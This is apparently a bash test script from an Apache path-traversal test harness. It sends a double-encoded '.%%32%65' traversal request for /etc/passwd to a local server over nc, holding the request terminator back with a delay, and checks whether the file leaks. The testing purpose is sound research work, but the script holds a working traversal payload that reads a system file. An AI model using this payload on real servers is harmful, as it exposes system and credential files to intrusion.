#!/bin/bash
set -u
DIR=test_fp
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache

TARGET="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"

# fp_case <name> <builder...> — runs the raw request stream and asserts the
# conservative no-leak expectation. Every case here documents a prediction that
# is WRONG: Apache leaks where a reasonable analyst would expect no leak
# (false positive). These intentionally FAIL the assertion.
fp_case() {
    local name="$1"; shift
    local log="$DIR/$name.log"
    { "$@"; } | tee "$DIR/$name.req" | nc localhost "$PORT" > "$log" 2>&1
    check "$name" "$log" no
}

echo "== 1. Surprise leak: delayed terminator is still processed (no 408) =="
fp_delay() {
    printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: close' "$TARGET" "$PORT"
    sleep 3
    printf '\r\n\r\n'
}
fp_case fp1_delayed_crlf_still_processed fp_delay

finish